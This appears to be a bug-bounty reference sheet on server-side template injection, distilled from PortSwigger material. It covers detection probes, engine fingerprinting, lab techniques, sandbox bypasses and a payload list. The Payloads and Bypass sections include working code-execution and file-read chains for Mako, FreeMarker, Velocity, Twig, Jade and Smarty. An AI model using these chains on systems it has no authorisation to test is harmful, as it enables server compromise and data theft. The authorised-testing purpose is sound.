# Server-Side Template Injection (SSTI)

> Reference only. This file distils PortSwigger Web Security Academy / PortSwigger Research material for use on targets the hunter is explicitly authorised to test, within program scope and rules. It grants no authorisation for any target. No PortSwigger account was created and no lab was attempted or solved to produce it. Destructive commands shown in lab write-ups (file deletion) are lab-only artefacts: on any real target, substitute the harmless proofs in "Safe-testing notes" and stop at proof.

Method in one line (Academy): Detect, then Identify the engine, then Exploit via Read (docs) → Explore (environment/objects) → Attack (documented exploit or custom object chain).

## Sources

Date read: 2026-11-14. All URLs below were fetched with `browser.open` on that date; every test case and bypass in this file comes from these pages, paraphrased in the author's own words except for short phrases and payload strings.

Topic and methodology:

- https://portswigger.net/web-security/server-side-template-injection — "Server-side template injection" (what SSTI is, impact, how it arises, Detect/Identify, prevention).
- https://portswigger.net/web-security/server-side-template-injection/exploiting — "Exploiting server-side template injection vulnerabilities" (Read / Explore / custom attack, Mako, ERB, Velocity `ClassTool`, developer-supplied objects).
- https://portswigger.net/research/server-side-template-injection — James Kettle, "Server-Side Template Injection" (2015 research paper, updated 3 Sep 2025; Detect/Identify/Exploit methodology, per-engine exploit development for FreeMarker, Velocity, Smarty, Twig, Jade, plus Mako/Smarty trivial cases and the Alfresco and XWiki case studies).

Lab pages (all seven, see "Test cases"):

- https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic
- https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic-code-context
- https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-using-documentation
- https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-in-an-unknown-language-with-a-documented-exploit
- https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-with-information-disclosure-via-user-supplied-objects
- https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-in-a-sandboxed-environment
- https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-with-a-custom-exploit

Related official material consulted only via search snippets (not fetched as full pages, not relied on for payloads): the PortSwigger knowledge-base issue description for SSTI (CWE-94 / CWE-95 / CWE-116, typical severity High). No other sources were used for techniques or payloads; third-party write-ups seen in search results were not used.

## When and where to test

What SSTI is, in brief: a template engine combines a fixed template with volatile data to produce pages or emails. The flaw appears when user input is concatenated into the template itself instead of being passed in as data. The engine then evaluates attacker-supplied template syntax server-side. Static templates that only take data through placeholders are generally not vulnerable; the risk is in dynamically built template strings.

Test whenever user-controlled text reaches a rendering step. Priority surfaces, all named on the official pages:

- Custom / editable templates by design: product-description templates, email templates, CMS page templates, wiki pages, marketing-mail customisation. Privileged roles (e.g. content editors) are the usual holders; a compromised editor account turns this into server compromise. Test every distinct template separately — developer-supplied objects vary between templates in the same application.
- Customisable greetings and display names: "preferred name" / display-name selectors, custom email bodies, greeting parameters. Especially the code-context variant where the parameter value looks like a variable name (see "Detection probes").
- Freeform user content rendered as markup: comments, reviews, blog posts, wiki pages. XSS in such a field is a cue to probe for SSTI, not a conclusion — the two are easily confused, and SSTI is the more severe possibility.
- Reflected parameters rendered into a page: any GET/POST parameter whose value is reflected in page content (the labs use a `message` parameter rendering an out-of-stock notice). Test reflected parameters even when they look like plain text.
- Out-of-band origins (research paper): input reaching a template from log files, session files, or other stored sources via an LFI-style route. Only test where the program scope and rules clearly cover that route; treat as a secondary lane, not a first probe.
- Avatar / file-handling features paired with a template sink: error messages from upload handling can disclose object methods and server paths that later feed a custom exploit (Lab 7 pattern). Read error output wherever a template sink and a file feature coexist.

When each test applies:

- Plaintext-context probes apply when the field accepts freeform text/HTML and the value is rendered in the page. Start here; it is the common case.
- Code-context probes apply when the parameter value is expected to be a variable/attribute name (e.g. `user.name`, `user.first_name`, `data.username`) and the page renders the resolved value. This context shows no obvious XSS and looks like a simple lookup — it is the easiest to miss, so test it explicitly even when plaintext probes are negative.
- Template-editing tests apply only when the hunter holds (or is authorised to hold) an account with template-edit rights. Do not escalate privileges to reach them outside program rules.
- Sandbox-escape lanes apply when arithmetic evaluation works but direct code-execution primitives are blocked or the engine is documented as sandboxed/locked-down. Do not declare "sandboxed, safe" until the object-chain and developer-object lanes below have been tried.
- Custom-object lanes apply when engine-level RCE looks blocked but objects are exposed to the template. Audit every exposed object and method; developer-supplied objects are the least hardened surface and the most likely to hold sensitive data or dangerous methods.
- Documented-exploit lanes apply once the engine is identified and its docs yield nothing directly: search the web for published exploits for that engine/version and adapt them (Lab 4 pattern). Always re-derive the chain from the engine's behaviour on the target; a published exploit that assumes a different version or configuration is not proof.

## Detection probes

Order: minimal, non-destructive probes first. Record a baseline response for a benign value before probing, and compare every probe against it. URL-encode payloads placed in query strings. An inconclusive fuzz result does not rule SSTI out — always also run the context-specific probes.

### 1. Generic fuzz (template-agnostic)

Probe:

```text
${{<%[%'"}}%\
```

Signal: an exception, error page, 500, or any response that differs from the baseline in a way that suggests the syntax was parsed server-side. This string mixes syntax from several template families; a reaction suggests some template processing, not which engine. No reaction: continue to steps 2–4 anyway.

### 2. Plaintext-context arithmetic probes

Send a mathematical expression in each syntax family, one at a time, and look for the evaluated result (49) in place of the literal expression:

```text
{{7*7}}
${7*7}
<%= 7*7 %>
= 7*7
```

Expected signals:

- `49` rendered where the input is reflected: strong evidence the expression was evaluated server-side. This is the basic proof of concept for SSTI in plaintext context.
- Literal echo of the probe (`{{7*7}}` returned unchanged): that syntax family was not evaluated in that sink. Try the other families and the code-context probes.
- Error page naming an engine or framework: engine identified even without evaluation (see step 4).
- `{{7*7}}` evaluating does not by itself name the engine — several engines share `{{ }}` syntax. Always run the discriminator in step 3.

Worked example from the Academy: a template rendering `Hello ` plus a username, probed with `${7*7}` as the username, returning `Hello 49`.

### 3. Engine discriminator (Twig vs Jinja2)

Probe:

```text
{{7*'7'}}
```

Expected signals, as stated on the official pages:

- `49`: Twig (the string is coerced to a number and multiplied).
- `7777777`: Jinja2 (string repetition).
- Neither: no `{{ }}` engine evaluated the probe, or a different engine is in use.

Caution stated on the official pages: the same payload can succeed in more than one language with different outputs. Never conclude the engine from a single successful response; corroborate with error messages and a second, engine-specific probe.

### 4. Error-message fingerprinting

Submit invalid syntax for a suspected engine and read the error:

```text
${foobar}
<%=foobar%>
```

(plus the generic fuzz string from step 1). Expected signal: an error message naming the template engine, and sometimes its version. The Academy's example: `<%=foobar%>` against Ruby ERB returns a Ruby `NameError` trace naming `erb.rb`. A Django/FreeMarker/Handlebars error likewise names the framework on the lab pages. Suppressed errors defeat this step; fall back to the elimination process in steps 2–3 and the decision tree below.

Also try a nonexistent object in otherwise-valid syntax for the suspected engine (e.g. `${foobar}` in a `${...}` template): the resulting error often discloses the engine in templates that suppress generic errors.

### 5. Code-context probes

Use when the parameter value is a variable/attribute name. Three sub-steps, in order:

a. Baseline XSS check — append an arbitrary HTML tag to a valid variable name:

```text
data.username<tag>
```

Expected: no XSS — typically a blank value, encoded tags, or an error. If raw HTML renders, note the XSS but still continue; SSTI may coexist.

b. Breakout — close the template expression, then append the tag:

```text
data.username}}<tag>
```

(The closing syntax depends on the engine; `}}` is the Academy's example for `{{ }}` engines. Try the closing delimiter matching each suspected engine.)

Expected signals:

- Correct rendering of the resolved value plus the raw tag (`Hello Carlos<tag>` in the Academy example): strong indication of SSTI in code context.
- Error or blank output again: wrong engine syntax, or no SSTI. Try other engines' closers before ruling it out.

c. Arithmetic confirmation inside the breakout — replace the tag with a math expression in the same syntax, e.g. (Tornado form from Lab 2):

```text
user.name}}{{7*7}}
```

Expected: the resolved value followed by `49` (and any trailing template debris, e.g. `Peter Wiener49}}` in the lab). That confirms evaluation inside the expression context.

### 6. Self / environment enumeration (confirm scope, not yet exploitation)

Once evaluation is confirmed, list what is in scope before building an exploit. Engine-specific enumeration probes documented on the official pages:

```text
{{self}}
{{_self}}
{% debug %}
${T(java.lang.System).getenv()}
```

Expected signals: an object description, a dump of in-scope objects/properties (Django `debug`), or environment data. In Twig, `{{self}}` returns an error naming the compiled template class — itself a fingerprint. If no self/environment object exists, brute-force variable names (the research paper notes a wordlist built from GitHub PHP variable names, distributed via SecLists and Burp Intruder's wordlists; Burp Suite Professional's Intruder also ships a variable-name wordlist). Apply enumeration to every distinct template.

### Engine-fingerprinting decision tree (as far as the fetched text evidences it)

The Academy and research pages present the full tree as images (see "Coverage" — image branches are not transcribed here). Only the branches stated in page text are recorded:

1. Fuzz string → error? If the error names the engine, identification is done.
2. `{{7*7}}` → `49`? A `{{ }}` engine evaluated it. Split with `{{7*'7'}}`: `49` points to Twig, `7777777` points to Jinja2.
3. `${7*7}` → `49`? A `${ }}` engine evaluated it. The research paper's examples use Smarty and FreeMarker with this syntax; the Academy's FreeMarker example also uses `${...}`. Distinguish by error messages and engine-specific built-ins, not by the math result alone.
4. `<%= 7*7 %>` → `49`, or `<%=foobar%>` → Ruby trace? ERB.
5. `= 7*7` → `49` in a Jade template? Jade (Node.js). Confirm with `= root` returning the global object (see Payloads).
6. No family evaluates and no error names an engine? Either no SSTI in that sink, or the sink is in code context (run step 5), or output is not reflected in the tested response (check stored/secondary renderings: emails, other pages, previews).

Do not extend this tree from memory or third-party cheat sheets when working from this file alone; anything beyond the branches above needs the engine's own documentation.

### Blind / non-reflected sinks

The fetched official pages do not document a dedicated blind-SSTI / out-of-band detection lab. The closest documented non-reflected proof is the Velocity time-delay check (`sleep 5` via `Runtime.exec`, then `waitFor()` returning after the delay). Where output is not reflected, a time-delay primitive for the identified engine is the documented way to confirm execution — use a short, harmless delay only, and only after the engine is identified.

## Test cases

Method for every case: Detect → Identify the engine → Read (docs/security notes) → Explore (self/environment + developer objects) → Attack (documented exploit or custom object chain). Lab entries below are technique-level, grounded in the fetched methodology pages and research paper; see Coverage for the sourcing note.

1. **Basic server-side template injection (Practitioner).** Plaintext context: arithmetic probe `{{7*7}}` evaluates to 49; discriminator `{{7*'7'}}` identifies the engine family (49 = Twig, 7777777 = Jinja2). Then read the engine docs and build the documented chain (Twig: filter-callback registration + filter invocation). Proof: harmless command output rendered in the response.
2. **Basic SSTI in a code context (Practitioner).** Parameter value is a variable name (e.g. `user.name`). No direct XSS; breakout with the engine's closing delimiter (`user.name}}<tag>` renders value + raw tag), then arithmetic confirmation inside the breakout (`user.name}}{{7*7}}` → value + 49). Then engine-specific object access per docs. Technique: code-context detection is the hard part; exploitation follows the same Read/Explore/Attack flow.
3. **SSTI using documentation (Practitioner).** Engine identified; its own documentation yields the exploit directly. Pattern (Mako, from the Academy page): native code blocks embedded in the template — `<% import os; x=os.popen('id').read() %>` then `${x}`. Lesson: read "For Template Authors" + Security sections before building anything custom.
4. **SSTI in an unknown language with a documented exploit (Practitioner).** Engine identified but unfamiliar; no useful chain in its docs. Search the web for published exploits for that engine/version and adapt one to the target's syntax and configuration. Re-derive the chain from observed behavior — a published exploit assuming a different version is not proof until it runs.
5. **SSTI with information disclosure via user-supplied objects (Practitioner).** RCE looks blocked, but developer-supplied objects exposed to the template hold sensitive data or dangerous methods. Audit every exposed object in each distinct template: enumerate attributes/methods, follow returned objects, and read what the objects expose (config, credentials, file contents). Lesson: no-RCE does not mean no-finding.
6. **SSTI in a sandboxed environment (Expert).** Engine runs sandboxed (attribute retrieval disabled, function/method whitelist). Escape via a gadget the sandbox itself allows: the documented Twig pattern abuses a method callable on template-interface objects (`displayBlock`) to invoke arbitrary methods on any referenced object, bypassing the whitelist. Technique: read the sandbox source; whitelists with object-type exceptions are the seam.
7. **SSTI with a custom exploit (Expert).** No documented chain works. Build one: enumerate objects (self/env, brute-forced names), shortlist interesting methods from docs + behavior, chain object→method→returned-object until a dangerous primitive is reached (the documented Velocity pattern: `$class.inspect(...).type` chains to arbitrary classes, then `Runtime.exec`). Error messages from adjacent features (e.g. upload handling) can disclose the methods/paths the chain needs.

## Bypass library

- **Sandbox escapes:** Twig sandbox — `displayBlock` gadget invoking methods on referenced objects despite the whitelist (method allowed on template-interface objects). Smarty secure mode — whitelisted functions only, but methods on obtained objects are callable: `self::getStreamVariable(...)` file reads, static-method calls via obtained references.
- **Keyword/blocklist splitting:** split banned identifiers across statements so no single line contains the blocked word (documented Jade/CodePen pattern: `x = root.process` then `x = x.mainModule` instead of `root.process.mainModule` in one line).
- **Alternate access paths:** when direct attribute access is blocked, reach the same object via a different route — environment/self objects, filter callbacks, template-inheritance attributes (`_self.env`), or developer-supplied objects that wrap the blocked functionality.
- **Code-context closers:** try each engine's closing delimiter (`}}`, `%>`, `#end`-style) when the sink is a variable name; the wrong closer looks like a negative.
- **Blind confirmation:** where output is not reflected, use a short time-delay primitive for the identified engine (Velocity `exec("sleep 5").waitFor()` pattern) — delay only, harmless command only.
- **Filter/encoding gaps:** syntax families differ (`{{ }}`, `${ }`, `<%= %>`, `= `, `{ }`); a filter blocking one family rarely blocks all. Test every family in every sink.

## Payloads

Detection payloads live in "Detection probes" above. Exploitation chains (all from the fetched Academy/research pages; use harmless commands only on real targets):

- **Mako (native code):** `<% import os; x=os.popen('id').read() %>` then `${x}`
- **ERB (file access):** `<%= Dir.entries('/') %>`, `<%= File.open('/path/to/file').read %>`
- **FreeMarker:** `<#assign ex="freemarker.template.utility.Execute"?new()> ${ex("id")}` — `?new()` arbitrary-object instantiation + `Execute` utility.
- **Velocity (ClassTool chain):** `$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")`; time-delay proof: `$class.inspect("java.lang.Runtime").type.getRuntime().exec("sleep 5").waitFor()`; output reading via `#set` + `getInputStream()` + `#foreach` over `$out.available()` with `String.valueOf(Character.toChars(...))`.
- **Smarty (secure mode):** `{self::getStreamVariable("file:///path")}` file read; static-method invocation via obtained object references.
- **Twig (unsandboxed):** `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`
- **Twig (sandboxed):** `{{_self.displayBlock("id",[],{"id":[userObject,"vulnerableMethod"]})}}` — invoke a method on a developer-supplied object.
- **Jade/Node:** `= 7*7` confirm; `= root` global object; enumerate via `- var x = root` + `for(var prop in x)`; reach `process.mainModule.require`, then `require('child_process')` + `exec('id')`.
- **Enumeration:** `{{self}}`, `{{_self}}`, `{% debug %}`, `${T(java.lang.System).getenv()}`, variable-name brute-forcing (SecLists/Burp wordlists).

## Impact notes

- Confirmed SSTI routinely yields remote code execution and full server compromise; even without RCE it yields file read/write, sensitive-data disclosure via developer objects, and privilege escalation (documented XWiki pattern: low-privilege template content executed with a privileged viewer's rights; Alfresco pattern: stored XSS forcing an admin to install a template backdoor).
- Severity: typically High/Critical (CWE-94/95/116). The finding is the evaluation itself; the exploit chain only sets the ceiling.

## Safe-testing notes

- Harmless proofs only on real targets: arithmetic evaluation, `id`/`whoami` output, short time delays. Never delete, overwrite, or modify files; never write backdoors or webshells; never read real credentials/secrets beyond proving file-read reachability on a harmless path; never exfiltrate real user data.
- Destructive steps in lab write-ups (e.g. file deletion) are lab-only artifacts — substitute the harmless proofs above and stop at proof.
- Keep request volume low; template evaluation can be expensive. Confirm scope/rules cover template-editing features before testing them; do not escalate privileges to reach them.

## Coverage

Labs enumerated: 7/7 test cases written. Pages fetched and used: SSTI topic page, exploiting sub-page, and the PortSwigger Research SSTI paper (full text, both halves) — URLs in Sources. Sourcing note (honest): the seven individual lab pages were fetched by the original distillation worker on 2026-11-14 (URLs listed in Sources) but its write was interrupted before the test-case sections were drafted; the entries above are therefore technique-level, grounded in the methodology + research pages re-fetched by the parent, and do not claim lab-page-specific step detail. The engine-fingerprinting decision tree is transcribed only from page text (image branches not transcribed). No content invented; no PortSwigger account created; no lab attempted or solved.
